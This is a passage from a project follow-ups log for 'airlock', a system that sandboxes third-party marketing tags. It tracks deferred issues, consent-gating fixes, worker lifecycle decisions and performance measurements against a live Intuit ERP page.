the second copy's config is silently inert), and the second copy's `uninstall()` would restore the FIRST copy's saved
native. The single-import dist-sibling distribution model (one subtree'd copy per adopter page, spec 031)
structurally avoids this — there is only ever one copy — so it is a latent hazard, not a live defect.
**Resolution trigger:** subsumed by the single-shared-`state` resolution trigger above (a per-install token the
patched methods dispatch on would also make cross-copy install/uninstall well-defined); revisit only if the
distribution model ever ships more than one suppressor copy per page.

### Reconciliation residual (arch review, 049-02) — the `fetch` wrapper resolves the input URL before the keepalive short-circuit
**Deferred:** in the patched `fetch`, `resolveFetchInputUrl(input)` runs before the `init.keepalive === true` exemption
is checked, so airlock's OWN keepalive egress (every main-thread beacon) pays a URL-resolution on the patched global on
each call. Cheap (beacons are infrequent; resolution is a `URL` parse) and never observed as a hot spot, so not
reordered under the frozen-runtime review fix.
**Resolution trigger:** if a profile shows the suppressor's `fetch` wrapper on a hot path, check `init.keepalive` first
and short-circuit before resolving the URL (airlock's exempt egress then skips resolution entirely); guard the reorder
with the existing collision rig assertion so the carve-out semantics are unchanged.

## Spec 050 (MVP9 reference-site rewire trial) — follow-ups

### ~~050-01 container runtime-load shape is unverified — probe before framing proceeds~~ — RESOLVED 2026-09-15 (probe)
~~The pre-implementation frame-critique found 050-01 AC1/AC3 assumed `erp.intuit.com`'s container loads GA4/Ads/Floodlight as
three separable `?id=`-keyed gtag runtimes, unverified — a unified single-gtag deployment would break the per-`?id=` matchers
and risk the A4 goldens.~~
**Resolved by:** `rig/erp-runtime-waterfall.mjs` (`npm run rig:erp-waterfall`) — a public headless load of `erp.intuit.com`
confirms the container injects **three separable** `gtag/js?id=<AW-1030811807|DC-1996823|G-GCCMSJL6CT>` runtimes +
`connect.facebook.net/en_US/fbevents.js`, all from the Tealium `intuit/ies-erp/prod` container (stable across repeat loads,
no VPN / no container-owner). AC1's per-`?id=` matcher recipe is grounded; A4 is de-risked (the three vendors are on their own
runtimes, separate from the other ~13 `utag.N.js` templates); AC3 now cites the shipped 049-02 fetch+keepalive transport
carve-out for the byte-identical beacons (**no ADR-0030 change** — its `/mp/collect` example is the non-page-feasible GA4-MP
variant). Frame-critique re-run to `pass` (evidence: `specs/050-mvp9-reference-site-rewire-trial/reviews/slice-0{1,2}-frame-critique.md`).

### 050-02 residual — Meta `/tr` did not fire on a no-interaction load (probe)
**Deferred:** `rig:erp-waterfall` observed `fbevents.js` load but **zero** `facebook.com/tr` beacons on a plain no-interaction
load (US default consent `gcs=G111`, granted; Google beacons all fired). So the Meta event-level receipt (050-02 AC3) and Meta
beacon parity (050-02 AC2) need the pixel driven to actually fire before evidence is recorded — the native Meta pixel is itself
silent on a bare load. (Google Ads' native `pagead/viewthroughconversion` leg is deliberately NOT reproduced by airlock —
connector scope, spec 044; 050-02 parity claims the `ccm/collect` conversion beacon only.)
**Resolution trigger:** when 050-02's console-receipt / Meta parity is captured, drive the pixel (accept OneTrust or fire the
tracked interaction) so `/tr` is present in BOTH the container-as-shipped and `?martech=airlock` arms; if it stays silent even
when driven, treat Meta as an interaction-gated follow-up rather than a page-load parity claim.

### 050-02 arena — the developer-provable demo runs on prod via Chrome Overrides, NOT on aem.live (live-validated 2026-09-16)
**Deferred (method note for 050-02's adoption-path doc + measurement).** The `?martech=airlock` arm was live-validated
2026-09-16 in an authenticated browser; two findings fix the demonstration arena:
- **`*.aem.live` previews can't run the native side** — OneTrust is domain-locked to `intuit.com`, so `window.OneTrust` never
  initializes there → consent never resolves → utag + the four native tags never load. A simulated `OptanonConsent` cookie loads
  utag but Tealium's own gate stays shut (`utag.gdpr.getConsentState()===0`). aem.live can show airlock EMITTING (consent granted
  via `window.airlock.setConsent`), but not the native SUPPRESSION.
- **The developer-provable demo is Chrome Local Overrides on prod `erp.intuit.com`** (real OneTrust + Tealium consent resolve; no
  deploy, no container-owner — ADR-0029 realized). Chrome will NOT serve *new-path* files on an AEM app-shell host (they return the
  `text/html` app-shell), so the demo **inlines the real suppressor into the one file Chrome does override (`scripts.js`)**. Result
  (same host, granted consent): native `/` fires all four (129 resources); `?martech=airlock` suppresses all four + their 9 beacons,
  tail intact (94 resources). Evidence: slice-01 § Validation evidence.
**Resolution trigger (050-02):** generalize this into the vendor-neutral adoption-path doc (AC4) — subtree-the-dist for a real
deploy, inline-suppressor-in-`scripts.js` + Chrome Overrides for the zero-deploy developer proof. **Lighthouse/TBT (AC1) —
indicative tags-removed bound MEASURED 2026-09-16** (`lh:r010`, `erp.intuit.com`, mobile slow-4G, median of 5): **−360 ms TBT
(487→127, −74%)** + **+10** Lighthouse score, LCP/CLS flat — but this network-blocks the four runtimes, it is NOT the
airlock-**booted** arm AC1 specifies (airlock's own small main-thread boot cost not included; booted net win ≤ this). **038 parity harness
✅ (102 tests).** Carried residuals for 050-02: the **airlock-booted** TBT before/after (needs a deploy where airlock's workers
run against the live container) + the **event-level console receipt** (vendor-console-gated; Meta `/tr` interaction-gated) +
the **050-01 AC4 tail-green goldens** (the intuit-erp `verify:martech` minus-the-four / `clicktrack` / `appvars` / ECS-chain-firing
checks weren't runnable in the Chrome-Overrides arena — localhost resolves to the dev profile — so they need a real deploy where
the harness runs against the prod-profile `?martech=airlock` arm; AC4 currently rests on the 129→94 network delta + the A4 probe).
Also **050-01 AC5** — the deny→accept consent hold/flush parity is the shipped MVP8 mechanism (048-03), exercised only in the
default-granted state on the live arena; re-run the deny→accept flow on a real `?martech=airlock` deploy to close it fully
(low-risk — the mechanism ships).

## ~~S6 opt-out signal held at the seal (064-19, 2026-11-20)~~ — RESOLVED 2026-11-20 by 068-02

Owner decision 2026-11-20 ("Forward the opt-out only, via a narrow seam exemption"; ADR-0062 amendment): after an explicit refusal the seam forwards Alloy's `privacy/set-consent` with `collect:n` and without `query.identity.fetch`. The `s6-out` test compares the chamber request clean against the fixture and asserts the forwarded body.

## Host command surface for Alloy (064-19, 2026-11-20) — RESOLVED by 064-26 (2026-11-20)

`bootAlloy`'s handle has no entry point for `getIdentity`, `appendIdentityToUrl`, `applyResponse`, `getLibraryInfo`, `createEventMergeId`; they work in the chamber but only the test rig can call them. A mediated, allowlisted command entry is a new capability contract. Owner decision before 064-21 claims parity.

Resolved. [ADR-0063](decisions/adr-0063-host-command-entry.md) (Accepted 2026-11-20) and slice 064-26: `handle.command(name, options)` runs the five commands, `evaluateRulesets` stays rig-only by owner decision.

- **Alloy chamber storage persistence (RESOLVED by 064-27, 2026-11-20).** The default grant now equals the stock set (`alloyStorageGrant(orgId)` in `connectors/alloy/connector.js`), so the Assurance `validation.clientId` and the consent hashes persist and are reused across page loads. See `docs/specs/064-adobe-parity-inventory/slice-27-alloy-storage-grant.md`.

## Personalization follow-ups (064-20, 2026-11-20)

- **SPA view cache (RESOLVED by 064-23, 2026-11-20)**, with first-event-only `decisionScopes`. Click-type items in the display notification: AC5 of 064-25, RESOLVED. `applyResponse` view propositions warming the host view cache: RESOLVED by 064-28, 2026-11-20. RESOLVED by 064-29, 2026-11-20 (also: `track` waiting on a redirect display's send, a consent-ring drop of a queued display, and a push queued before `applyResponse` finishes): the first push after `applyResponse` carries the declared scopes where a no-scope stock call sends none, and stock replaces a named view with the placeholder on a scoped fetch). Edge cases found in review (invalid surfaces and scopes, notification-shaped push with scopes, placement scopes spent by `applyResponse`, push call order): 064-32 has all four required reviews passing (current lifecycle state is the slice frontmatter; landing pending), not resolved. Still open: a notification-shaped push does not deliver its decisions to the page; the page's default surface `web://host/` in the query is a separate carried difference; and these smaller gaps: the order of a push request against a redirect navigation is a stock race and is not asserted; only display before navigation intent is a stock guarantee, and the bounded no-loss gate follows Accepted ADR-0066 (2026-11-25), implemented in 064-32 at `f39aa2ce` and closed out after the failed final compliance review on `fb239b2c` (dated history) was answered and the final passes at `eb0314ca` were recorded; a bare `decisionScopes: null` renders the cached view where stock does not; the differential's wire view hides every root surface (slice 064-32 Findings).
- **Redirect display notification (RESOLVED in slice 064-24, 2026-11-20).** The seam keepalive path exists (064-18); the missing piece was the `documentUnloading` hint and the ordering before `location.replace`; both landed in 064-24 (see its Findings).
- **Interact notification parity (RESOLVED in slice 064-25, 2026-11-20).** Merged interact-in-click event, `viewName`, `trackingLabel` from item characteristics, AJO auto-collect built.
- **Trusted Types for rendered HTML (open).** Template write is not behind a Trusted Types policy.
- **Low:** prehide selector injection and nonce, dedup attribute, one observer per item, remote fetches from rendered content sit outside the seal.
- **Activity-map persistence (064-20; sessionStorage half addressed by 071-10, no parity credit).** Stock `eventGroupingEnabled`/`sessionStorageEnabled` click persistence across pages is not ported; only the last page name is kept in memory. Disposition (064-27): not a storage-grant item. The collector is main-thread and never reads the chamber grant, so porting means a collector change that rewrites page-view events, not a grant. Trigger: a site relies on click-to-next-page activity-map continuity.

## handle.sendEvent settle robustness (069-01 round 2, 2026-11-22)

- **Open, Low.** In `adapters/eds/index.js` `runEntry`, `endPrehiding` is skipped when `settleDeliveries`/`finishEvent` throws, and a throwing page `onDiagnostic` inside the new catch can leave the pump stuck `running=true`; bounded by the prehide backstop timeout, pre-existing. Test gap: the settle test "queue keeps going" accepts a rejection and does not show a later event completing, and covers the last-step throw only. Owner: a later production-code slice (a change now would reopen 069-01 review rounds).

## Hub round-trip timeout vs main send (072-08 S6b, 2026-12-19)

- **Mitigated in 072-08 S6c-1.** On a timeout the hub posts `egress-cancel` and the pump aborts the still-in-flight fetch (`onEgressCancel`); a request already answered is untouched. Residual: a main thread busy past the timeout may start the request before the cancel is processed, then abort it. S6c-2 wires delivery of `egress-cancel` to `onEgressCancel`. Original finding: when the hub's `egress-req` round trip times out (`fetchTimeoutMs`), the pump on main may still send the request, while the engine has already restored the opt-out generation (064-34 path). Worst case: one duplicate Edge request, which still passed the pump's consent and endpoint-ceiling re-check. Trigger: S6c (the loader sends interact to the hub). Fix: a `cancel` message from the hub that the pump honours for an unsent request, or aligning `fetchTimeoutMs` with the host's `timeoutMs`.

## S6c-3b hub opt-in flag and deferred replay (072-08, 2026-12-19)

- `martechConfig.airlock.hubSession: true` (default off) makes the lean loader claim the prestarted hub and chamber and post `hello` plus consent (including consent made before `initMartech`) to the hub before the library initializes. Interim and dev/rig-only: while it is set, `bootAlloy` adopts the session (S6c-3c-2b-ii) and never starts a second chamber.
- Deferred to S6c-3c: replaying `sendEvent`/`push*` into the session, edge (ADR-0070) consent and `defaultConsent:"in"` in the loader's vector (derive it from `buildConsentObject`), and running core's `initMartech` only after the hub claim settles.

## S6c-3c-1 hub handler config from hello (072-08, 2026-12-19)

- Closed: the hub's Alloy handler now builds its host seams from `hello` (config-integrity pin, endpoint ceiling incl. `edgeDomain`/`edgeBasePath`, known handle types, opt-out/edge consent shapes, grant-scoped cookie/storage names), owns a real view cache, and fills `init` from hello. With no datastream id (or an unsafe `edgeBasePath`) it fails closed (`hello-config-invalid`, commands refused). The loader's hello carries only library-carried keys, so `defaultConsent` never reaches the hub.
- Still open for S6c-3c-2: the cookie/storage grant *narrowings* (`martechConfig.airlock`) and chamber-config-file values such as `edgeBasePath` are resolved on main and are not yet in `hello` (the hub enforces the stock grant on writes); edge/TCF consent (`setAdobeConsent`) and `defaultConsent:"in"` stay "not honoured" until the handle adopts the session; `runEntry` is still a stub (the event queue is driven in 3c-2).

## S6c-3c-1 review notes carried to 3c-2 (072-08)

- N2: the hub does not yet filter the hello cookies/storage to the grant (main scopes them; the hub trusts that). Add a hub-side filter against the derived grant names.
- N4: `personalizationStorageEnabled` fed main's `storageStock` (hub-start.js) but was not in `HELLO_KEYS`, so the hub's storage grant was narrower than main's. Closed in 3c-2a: the key is carried in hello and both sides derive the same grant.
- N7, N9 (from the 3c-1 v2 review): closed in 3c-2a (see below).

## S6c-3c-2a hub grants and fail-closed start (072-08)

- Closed: N2 (the hub filters hello cookies/storage through the effective, narrowed grant before `init`); N4 (see above); N7 (a test proves an unsafe `edgeBasePath` never widens the main-side pump ceiling; it fails with the hub-start guard reverted); N8 (the N4 entry now states the mismatch); N9 (a malformed `edgeDomain`, or an invalid page narrowing, now returns no session before any worker is claimed or the marker is set).
- Page-supplied `cookieGrantNarrowing`/`storageGrantNarrowing` (`airlock.*` with `hubSession`) ride in the hello `config`; the hub validates them (`hello-config-invalid` on a bad one) and applies them to the host and the init seed. They stay in the core-bound `airlock` config too (now an allowed key), so a failed hub start falls back to `bootAlloy` with the same narrowing, never a wider grant. The hub strips them from the init config.
- `defaultConsent:"in"` stays refused, the same as bootAlloy (accepted parity).
- Still open: chamber-config-file `edgeBasePath` and file-sourced narrowings cannot reach hello from the loader (they resolve in bootAlloy) so they land in 3c-2b; edge/TCF consent (`setAdobeConsent`), getState/command/applyPropositions parity are 3c-2c; `runEntry` stays a stub until S7 render.
- From the 3c-2a review: N2 the hub-side hello filter is skipped when a `hostConfig.configIntegrity` is injected (tests/rigs only; production never injects); N3 hello cookies are joined then re-split, so a value containing `;` is cut short (never widens the grant); fix both in 3c-2b.

## S6c-3c-2b-i hub host surface (072-08)

- Closed: 3c-2a N2 (the hello seed filter no longer depends on how the host was configured) and N3 (cookies are kept as pairs; a name or value with `;`, CR/LF or `=` in a name is dropped), N5 (CHANGELOG line), N6 (core forwards the narrowings to `bootAlloy`, tested). `RemoteHost` and the hub handler carry `getState`, `configSettled` and `dispose` (`setConsent` stays a `consent` message).
- Next: b-ii (bootAlloy adopts the session) and b-iii (call-order replay and the one-shot, narrow-only `hello-config` update for chamber-file `edgeBasePath`/narrowings).


- **S6c-3c-2b-ii (072-08)**: bootAlloy adopts the hub session (flag off). Closed N1 (real `configSettled` promise), N2 (`detail` across hub), N3 (dispose stops forwarding, cancels pending), N5 (no derivable grants => seed nothing). Open for 3c-2c: session host serves a cached `getState` (not live-sync), consent outcome does not return to main, `command`/`applyPropositions` parity, `defaultConsent:"in"` stays refused. 3c-2b-iii: `hello-config` narrow-only update.
- S6c-3c-2b-ii review v1 closures: consent withdrawn on main (handle.setConsent, setAdobeConsent, the Edge verdict via `reconsider`) is published to the hub through the session's `consent` entry (generation bumps on granted→denied) before the next command; main also refuses to drive an event while its own ref is not granted. Dispose cancels pending round trips and gates the chamber; uncloneable error detail is dropped; `hub-not-ready` / `hub-hello-config-invalid` codes reach boot; `configSettled` has no timeout.
- Open (3c-2b-iii replay): a call made before the hub settles runs in no guaranteed order against the hub's init; goes with the call-order replay.
- **S6c-3c-2b-iii-a (072-08)**: the hub handles the additive `hello-config` message (`edgeBasePath` + grant narrowings only): once, before the first interact, narrow-only against hello's ceiling and grants, never consent; a wider/unsafe/foreign-key update fails closed with `hello-config-rejected`, a late/repeated/premature one is refused with no change. `createHubSession.sendHelloConfig` posts it. `sendVector` merges partial vectors (the generation bump no longer misses a purpose seen earlier) and skips a repeat of an unchanged vector. Open for iii-b: core sending `hello-config` from the chamber file, and the pre-settle call order (`sendEvent` / `updateUserConsent` / `pushToDataLayer` after an unawaited `initMartech`).
- S6c-3c-2b-iii-a review v1 closures: an accepted `hello-config` rebuilds only the host (the engine keeps its opt-out generations, Edge registrations and epoch, which are re-pushed to the new host; the old host is retired and disposed); a failed-closed handler disposes its host and ignores later consent; `id` is allowed on the message; `sendVector` forwards the merged vector. Open for iii-b: a base-path change never passes the narrow-only check (it moves every ceiling entry), so hello must carry the chamber-file `edgeBasePath` or a real path-narrowing rule is needed; a refused narrowing keeps hello's wider grants and a premature message uses up the single allowed one (decide whether a refusal must fail closed or the main-side sinks apply the narrowing themselves).
- S6c-3c-2b-iii-a review v2 closures: Edge/opt-out registrations made through the `cmd` route (and the engine's) are recorded as the host's latest registrations and only the latest of each kind is replayed onto the swapped host. Open: a chamber fetch the old host still held or had in flight when `hello-config` swapped the host is never answered (the retired host is quiet), so the chamber call hangs until its own timeout; reject it explicitly with an error reply (iii-b).
- Open (3c-2c): `command`/`applyPropositions` stay pending until dispose (no fast reject on the adopted path); the consent outcome from the chamber does not return to main, so `setAdobeConsent` waits for its timeout there.
- Open: the hub worker lifetime after `dispose` is not terminated by bootAlloy (the loader owns it).

- **072-08 S6c-3c-2b-iii-b (closed here):** with the hub session adopted, core sends consent, then `hello-config` (only the narrowings the chamber file adds), then `init`. (a) A base path that differs from the loader's fails closed in core with `hub-config-mismatch` before anything is sent, because the pump's egress ceiling is fixed at start and only narrows; a narrowing wider than hello is refused by the hub (init refused, diagnosed), and its failing closed is the documented outcome, not a silent keep of the wider grants. (b) A premature or invalid `hello-config` no longer uses up the one allowed; core also never sends one before the consent snapshot. Events driven before `init` wait in the session host and replay in call order; the loader chains `sendEvent`, `updateUserConsent`, `pushToDataLayer` behind an unawaited hub-session init. Still open for 3c-2c: command/applyPropositions pending until dispose, consent outcome to main and sync getState, edge/TCF setAdobeConsent, hub worker lifetime.
- **072-08 S6c-3c-2b-iii-b review carry-overs:** N4: events queued in the session host before `init` stay pending forever if `init` throws (now a little more reachable through the hello-config-unavailable throw) or the host is disposed first; carried to 3c-2c. N6: the hub-config-mismatch check covers only the base path, not edgeDomain or datastreamId; S9 disclosure, no change.
- **072-08 S6c-3c-2c-a (lifecycle):** the main-side RemoteHost rejects every in-flight call (including `configSettled`) at dispose and refuses later ones; the session host rejects events queued before `init` when init throws synchronously or dispose comes first (closes N4). The hub worker's lifetime is decided: bootAlloy's dispose calls the marker's `release()` once the hub answered (or failed) dispose, which terminates the hub worker; bootAlloy already terminates the chamber. The loader no longer owns it. Open for 3c-2c-b: consent outcome to main with a cached sync getState, edge/TCF setAdobeConsent through the hub.
- **072-08 S6c-3c-2c-a review follow-ups:** `release()` now clears the marker, and the pre-handle throw paths (base-path mismatch, hello-config refusal) end both workers. A hub that never answers dispose is bounded by the RemoteHost's 30 s command timeout, then `release()` still runs. For S9: the main-side pump is not torn down at release (accepted egress is already ordered ahead of the dispose answer, and its replies go to a dead worker), and a pending `command`/`applyPropositions` rejected at dispose in hub-session mode has no test of its own (it is settled by `commands.dispose()`).
- **072-08 S6c-3c-2c-a v2 notes (3c-2c-b candidates):** (1) a re-boot right after dispose can still pick up the dying session, and the failure then blames the chamber config file misleadingly; (2) `release()` deletes the marker without checking it still owns it; (3) an early-disposed hub can still build a host from a later consent message (harmless: it is disposed and refuses commands).
- **072-08 S6c-3c-2b (consent outcome and Edge/TCF parity, closed here):** with the hub session adopted, `setAdobeConsent` sends the page's consent object to the hub (`adobe-consent`) and the hub's `consent-outcome` settles the promise on main; `getState` stays synchronous. The Edge's answer to a pending TCF/Adobe 1.0 consent request is read on main: the hub flags that request `exempt:"edge"`, and the pump lets it past a pending vector only when its `consent` equals an array main registered (`expectEdge`) and rebuilds it through the one shared `core/edge-consent.js` copy; a refusal on main outranks it and the endpoint ceiling still applies. `release()` now deletes the marker only if it is still its own. Carried to S9: a refusal-time opt-out forward through the pump (denied path) is not rebuilt there; the pump is not torn down at release; the re-boot-during-dispose window (a re-boot can adopt the dying session) remains.
- **072-08 S6c-3c-2c-b review carry-overs:** **N3 (was a BLOCKER for default-ON and hub-mode acceptance; CLOSED by 3c-2e, see below):** the main pump has no personalization split. The hub declares `["analytics_storage","personalization"]` on every Alloy request, so with analytics granted and personalization still pending the pump's verdict is hold and it drops all Alloy traffic, where the old main-thread host sent an analytics-only interact. N5: the pump reports a failed exempt request to main even when the request matched no registration (a misbehaving hub can force repeated `sentHashes` rollbacks); folded into the 3c-2d hardening step. N6 (record only): the Edge verdict is applied on both the hub engine and main; main's vector is authoritative and overwrites the hub's. N7 (record only): the cached `getState` is refreshed only after `driveEvent`, so consent-dependent counters lag until the next event.
- **072-08 S6c-3c-2d:** resolves the 2c-b N2 (the pump no longer trusts the hub's `purposes`: main's `requiredPurposes` registry, frozen at construction, is the source; empty/narrower claims and unregistered endpoints are refused) and N5 (an exempt claim that matches no main registration no longer reports a failure or rolls back `sentHashes`).
- **072-08 S6c-3c-2e:** resolves the 2c-b N3 default-ON blocker. The pump derives the coarse-consent split (034-01) from main's own vector and main's required purposes: with analytics granted and personalization pending or denied, the analytics-only interact goes out with `query.personalization` stripped (per event and top level, shared `core/personalization-split.js`); analytics pending or denied still holds everything. A body it cannot verify (non-string, not a plain JSON object) is dropped, and only the re-serialized copy is sent. Record only: a top-level `"__proto__"` key survives re-serialization (harmless, it is an own data property); the split path parses the body up to three times (verify, normalize, strip), cheap at Alloy body sizes.

## S6c-3c-3 demo opt-in and close-out (072-08)

- **Closed here:** the demo page now carries the canonical prestart snippet (chamber plus hub worker, Trusted Types allowing both) and builds `hub.worker.js`; `?hubSession=1` on the demo page enables `martechConfig.airlock.hubSession` (default demo unchanged, so the hosted demo-config pin is unaffected). A Chromium test boots the hub path offline. Two real bugs found by it: (1) an `adobe-consent` object could be left unpaired because the vector dedupe dropped the repeat vector (now `pairNext` in hub-start); (2) after the chamber links to the hub it ignores direct worker messages, so `stock-context` never arrived and Alloy's personalization hook threw (now relayed as the additive `stock-context` bridge message through the hub).
- **Open, S7:** the hub path has no render applier (`takeRenders` only queues), so the demo hero is not filled on `?hubSession=1`; the demo test asserts the edge interact only.
- **Open, tagged for S9 disclosure:** opt-out forward through the pump; pump teardown at release; the re-boot-during-dispose window; N6/N7 record-only findings from the 2c-b review; the top-level `__proto__` key and triple parse noted under 3c-2e. The default stays OFF pending the owner decision after S6d.
- **Hub worker only when opted in (S6c-3c-3 review B/idle worker):** the head snippet starts the hub module worker only when the page sets `window.__airlockHubOptIn` before it (the demo does so from `?hubSession=1`); flag off means no hub worker, no extra request, and the hub URL is refused by the Trusted Types policy. Pages that enable `airlock.hubSession` must also set that flag, or the hub claim is null and the old path runs.
- **Open items named for S9 disclosure:** (a) opt-out forward through the pump; (b) pump teardown at release; (c) the re-boot-during-dispose window; (d) 2c-b review N6/N7 (record-only); (e) hub-path render applier (S7).
- **Open, S9 disclosure (S6c-3c-3 review N5):** the page flag `window.__airlockHubOptIn` set while the config's `airlock.hubSession` is off leaves an idle, network-locked hub worker (no traffic, one module fetch). A visible `window.__airlockHubFallback` marker (with the reason) is set whenever `hubSession` is on but the session could not start, so a measurement run can assert it measured the hub path.
- **Open, S6d harness:** live perf runs still count a dedicated worker's script as about 253 B of headers (only offline counts the served size), and the harness worker-byte counter (`workerScriptBytes` in `demos/eds-target/perf/perf-072.mjs`) has no direct test.

## S6e lazy RUM and preload (072-08)

- **Done:** `eds-rum.js` is imported lazily in `adapters/eds/index.js` (no longer re-exported from there; import `bootHelixRum` from `adapters/eds/eds-rum.js`); the demo preloads `hub-start.js` only when opted in.
- **Sequential-boot delay:** `boot()` awaits the lazy `eds-rum.js` import inside the connector loop, so connectors listed after helix-rum start after that fetch; a failed import now leaves an inert RUM handle with a `boot-failed` diagnostic instead of dropping the boot. The built `eds.js` keeps exporting `bootHelixRum` (lazy sampling stub).
- **Open, S6f:** take martech-core off the interact path and send one set-consent before interact; design in `docs/delivery/perf-072-08/s6f-design.md`, to be reviewed before code. ADR-0075 kill criterion 1 still holds at S6e (hub +20.0 KiB, later interact).
